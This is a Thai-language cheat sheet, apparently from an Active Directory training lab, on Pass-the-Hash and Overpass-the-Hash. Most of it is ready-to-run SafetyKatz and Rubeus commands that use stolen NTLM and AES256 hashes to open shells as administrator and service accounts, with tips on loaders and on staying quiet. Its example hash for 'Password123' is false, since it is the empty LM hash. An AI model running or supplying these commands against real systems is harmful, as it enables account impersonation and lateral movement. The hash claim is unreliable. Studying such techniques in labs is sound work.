## ก่อนอื่น ต้องเข้าใจว่า Windows เก็บรหัสผ่านยังไง

Windows ไม่ได้เก็บรหัสผ่านแบบ "Password123" ตรงๆ แต่เก็บเป็น **Hash** ซึ่งเป็นรหัสที่แปลงแล้ว เช่น

```
Password123  →  aad3b435b51404eeaad3b435b51404ee
```

> เหมือนเอารหัสผ่านไปบด แล้วได้แป้งออกมา — ใช้แป้งนี้แทนรหัสผ่านตัวจริงได้เลย

---

## Pass the Hash (PTH)

**แนวคิด** — ไม่รู้รหัสผ่านจริง แต่มี Hash → เอา Hash ไปใช้แทนได้เลย

```powershell
# ใช้ SafetyKatz ยิง Hash เพื่อเปิด cmd.exe ในสิทธิ์ของ Administrator
SafetyKatz.exe "sekurlsa::pth /user:administrator /domain:dollarcorp.moneycorp.local /ntlm:aad3b435b51404ee /run:cmd.exe"
```

> เหมือนมีกุญแจปลอมที่ทำมาจากรอยกุญแจจริง — เปิดประตูได้เหมือนกัน

---

## Over Pass the Hash (OPTH)

**แนวคิด** — อัปเกรดจาก Hash ธรรมดา → แปลงเป็น **Kerberos Ticket** แทน

ทำไมต้องอัปเกรด? เพราะบางระบบบล็อค NTLM แต่ยอมรับ Kerberos

```powershell
# แบบที่ 1 — ใช้ NTLM Hash (ไม่ต้องการสิทธิ์ Admin)
.\Loader.exe -path .\Rubeus.exe -args asktgt /user:techservice /rc4:c1c22b74ac5f2254b877937fe735fba1 /domain:tech.corp /createnetonly:C:\Windows\System32\cmd.exe /show /ptt

# แบบที่ 2 — ใช้ AES256 (เงียบกว่า แต่ต้องการสิทธิ์ Admin)
Rubeus.exe asktgt /user:administrator /aes256:abc123... /opsec /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

> `/ptt` = Pass The Ticket คือเอา Ticket ใส่ memory เลย ไม่ต้องบันทึกไฟล์

```powershell
SafetyKatz.exe "sekurlsa::pth /user:administrator /domain:dollarcorp.moneycorp.local /aes256:<aes256keys> /run:cmd.exe" "exit"
```

```powershell
SafetyKatz.exe "sekurlsa::pth /user:administrator /domain:dollarcorp.moneycorp.local /ntlm:af0686cc0ca8f04df42210c9ac980760 /run:cmd.exe" "exit"
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "sekurlsa::pth /user:svcadmin /domain:dollarcorp.moneycorp.local /aes256:6366243a657a4ea04e406f1abc27f1ada358ccd0138ec5ca2835067719dc7011 /run:cmd.exe" "exit"
```

```powershell
.\Loader.exe -path .\Rubeus.exe -args asktgt /user:techservice /rc4:c1c22b74ac5f2254b877937fe735fba1 /domain:tech.corp /dc:tech-dc.tech.corp /ptt
```

---

## สรุปความต่าง

|                    | Pass the Hash | Over Pass the Hash          |
| ------------------ | ------------- | --------------------------- |
| ใช้อะไร            | NTLM Hash     | NTLM Hash → Kerberos Ticket |
| เงียบแค่ไหน        | พอใช้         | เงียบกว่า                   |
| บล็อค NTLM ได้มั้ย | ❌ ใช้ไม่ได้   | ✅ ยังใช้ได้                 |

---

